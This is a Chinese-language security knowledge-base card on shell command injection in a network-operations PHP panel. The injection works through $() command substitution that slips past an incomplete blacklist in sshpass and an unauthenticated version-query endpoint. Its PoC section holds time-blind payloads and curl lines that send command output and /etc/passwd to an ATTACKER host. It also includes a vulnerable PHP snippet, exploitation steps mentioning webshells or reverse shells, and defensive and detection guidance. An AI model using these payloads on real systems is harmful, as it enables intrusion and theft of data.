---
id: web-php-rce-sshpass-netops-panel-dollar-paren-bypass
title: 网管运维面板 sshpass 与版本查询接口命令拼接注入：过滤 &&、||、重定向与反引号却漏 $()，命令替换盲执行并 curl 带外回显
type: scenario
domain: web
path: web/php/rce
technique: sshpass-shell-command-injection-dollar-paren-bypass
tags:
- php
- command-injection
- blacklist-bypass
- command-substitution
- sshpass
- netops
- rce
- out-of-band
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V975
  verified_at: '2026-11-20T21:19:32+08:00'
  notes: 已对照原文及10张图核对：0x03 sshpass 登录扫描尝试 &&/||/>/</反引号均报错后 $(sleep 5) 延迟约5秒（图06 Burp 5058 millis）、0x07 未授权版本查询接口 server 参数 $(curl) 带外回连（图10 VPS 收到含 passwd 的 PoC 头）均一致；修正时间盲 PoC：原文成功载荷为 $(sleep 5)，原卡写 host=127.0.0.1;$(sleep 5) 多出原文未证明放行的分号（&&/|| 已确认被过滤），改为 host=$(sleep 5)。跳过项核对：登录页口令回填、存储/反射 XSS、TP3 where SQLi、SSRF 草稿（已 reject，见 ingest/rejected/index.jsonl 1348 行，与 web-generic-ssrf-curl-redirect-protocol-surface-suffix-whitelist-bypass 同机制）、base64 data URI 上传（对应 verified 卡存在）、0x07 并入本卡，均成立；组件排查/端口扫描/目录爆破为工具流程。未实机复现
url: /docs/web/php/rce/web-php-rce-sshpass-netops-panel-dollar-paren-bypass/
draft: false
kb_aliases:
- sshpass 命令注入
- $() 命令替换绕过
- 运维面板命令注入
- 反引号过滤绕过
- 版本查询接口未授权 RCE
- $(sleep 5) 时间盲命令执行
---

## 一句话结论

网管/运维类面板在实现 SSH 登录扫描、版本查询等功能时，常把用户输入的账号、密码、IP、服务器地址直接拼进 `sshpass` 或其它 shell 命令；当黑名单只过滤 `&&`、`||`、`>`、`<` 和反引号时，仍可用 `$()` 命令替换执行任意命令——`$(sleep 5)` 可做时间盲验证，`$(curl ...)` 可把命令输出带外回传到自建服务器或写进自定义请求头，后台功能与未授权接口均可形成 RCE。

## 原理

- **拼接点**：类似 `sshpass -p <password> ssh <user>@<host>` 的运维实现通常经 `exec`/`system`/`shell_exec`/`passthru` 交给 `/bin/sh -c`。账号、密码、主机都是表单字段，若直接做字符串拼接且未用 `escapeshellarg` 包裹，shell 元字符即生效。
- **黑名单枚举不全**：shell 的命令替换有两种语法——反引号和 `$()`，二者语义等价。过滤反引号并不等于过滤命令替换；`$` 与括号被放行时，`$(command)` 会在原命令执行前先运行 `command`，其输出（可能为空）替换到原位置。
- **盲验证**：`$(sleep 5)` 返回空字符串，拼接后的命令照常执行，但整体响应会多出约 5 秒；与普通输入对比响应时间即可证明命令执行，无需回显。
- **带外回显**：无回显时，在 `$()` 内执行 `curl`，把 `id`、`cat /etc/passwd` 等输出放进 URL 路径、POST 请求体或自定义 Header 发往攻击者服务器，即可在 VPS 侧读到命令结果。
- **第二个入口**：同一产品里负责获取网管机器版本的接口把 `server` 参数拼进 shell 且无需登录；同一套 `$()` 手法即可未授权执行命令，并用 curl 自定义 Header 带出文件内容。可见运维类面板的多个功能点往往共享同一套不安全的命令拼接方式。
- **为什么是 RCE 而非信息泄露**：注入位置位于 `sshpass`/查询命令的命令行中，攻击者可替换为任意系统命令，权限取决于 Web 服务进程账号。

## 触发条件

- 存在运维类功能（SSH 登录扫描、ping/traceroute、服务状态、版本查询、批量执行等），用户输入被拼进 shell 命令。
- 防护仅为不完整黑名单（如只挡 `&&`、`||`、重定向符、反引号），或只用 `str_replace`/`preg_replace` 删除少数符号。
- 命令执行函数未被 `disable_functions` 禁用；后台功能需有效账号，未授权接口则直接可达。
- 获得授权后进行测试；对生产系统执行 `sleep`/`curl` 前确认影响范围。

## 利用步骤

1. 抓包定位运维功能参数（用户名、密码、主机、server 等），确认其进入 shell 类功能。
2. 做元字符枚举：分别提交 `;`、`&&`、`||`、`|`、`>`、`<`、反引号、`$()`、换行；根据报错与响应差异判断哪些被过滤。
3. 对疑似命令替换用 `$(sleep 5)` 做时间盲验证，与正常请求的响应时间对比（建议多次测量排除网络抖动）。
4. 若有回显，直接用 `$(id)`、`$(whoami)` 确认；若无回显，执行 `$(curl http://VPS:端口/$(id|base64 -w0))` 或 `$(curl -X POST --data "$(id)" http://VPS:端口/)`，在 VPS 访问日志中读取结果。
5. 拿到命令执行后按需写 WebShell 或反弹 shell；文章场景是拿 shell 后拖源码继续审计，找出更多未授权入口。
6. 记录请求/响应与带外日志作为证据，测试后清理落地文件。

## PoC

```text
# 时间盲验证：在主机/用户名等拼进命令的参数中提交，响应约延迟 5 秒，证明 $() 被 shell 执行
host=$(sleep 5)

# 带外回显：命令输出 base64 后拼进 URL 路径
server=$(curl http://ATTACKER:8080/$(id | base64 -w0))

# 变体：把文件内容放进自定义 Header 发到攻击者服务器
server=$(curl http://ATTACKER:8080/ --header "PoC: $(cat /etc/passwd)")
```

```php
// 危险拼接形态示意：黑名单只删了反引号与几个分隔符
$host = str_replace(['`', '&&', '||', '>', '<'], '', $_POST['host']);
exec("sshpass -p '{$pass}' ssh {$user}@{$host}");
// $host 中仍可用 $(...) 触发命令替换
```

## 变体与关联

- **分隔符黑名单补全**：只删 `;`、`&&` 时 `&`、`|`、`||` 仍可拼接，详见 [[web-php-rce-command-separator-blacklist-partial-replace]]。
- **命令名等价改写**：命令名本身被过滤时可用引号、反斜杠、位置参数、编码、通配符等改写，详见 [[web-php-rce-command-name-blacklist-equivalent-rewrites]]。
- **无回显外带**：`exec` 无回显时用 curl `--data "$(命令)"` 外带结果，详见 [[web-php-rce-exec-silent-curl-oob-exfil]]。
- **sshpass 自身风险**：`-p` 密码会出现在进程列表（`ps aux`），同机低权用户可读；`-v` 调试输出也可能泄露口令。审计时留意运维面板的日志与进程。
- **其它命令替换形态**：`${IFS}` 替代空格、`$'...'`、进程替换、换行 `%0a` 起新命令均可作为黑名单绕过备选。
- **若被 escapeshellarg 包裹**：单参数注入基本失效，应转向参数注入（如 ssh 选项注入 `-oProxyCommand=`）或其它功能点。

## 检测与防御

- **根治**：不要经过 shell 拼接。使用 `proc_open` 的数组参数形式、PHP `ssh2` 扩展或专用库执行 SSH 登录；主机、端口、用户名做白名单/格式校验。
- **黑名单不可靠**：`escapeshellarg`/`escapeshellcmd` 只能作为纵深，不能替代参数化与白名单；禁用 `exec/system/shell_exec/passthru/popen/proc_open` 等函数或限制其可用命令。
- **接口层**：所有运维接口强制鉴权与操作审计；未授权 PHP 散文件应删除或纳入路由鉴权。
- **检测**：请求参数中出现 `$(`、反引号、`${`、换行、`;`、`|` 等组合；同一接口响应时间异常（sleep 盲注）；Web 进程发起对非常规外部地址的 curl 连接；`sshpass` 进程参数中出现非预期字符。
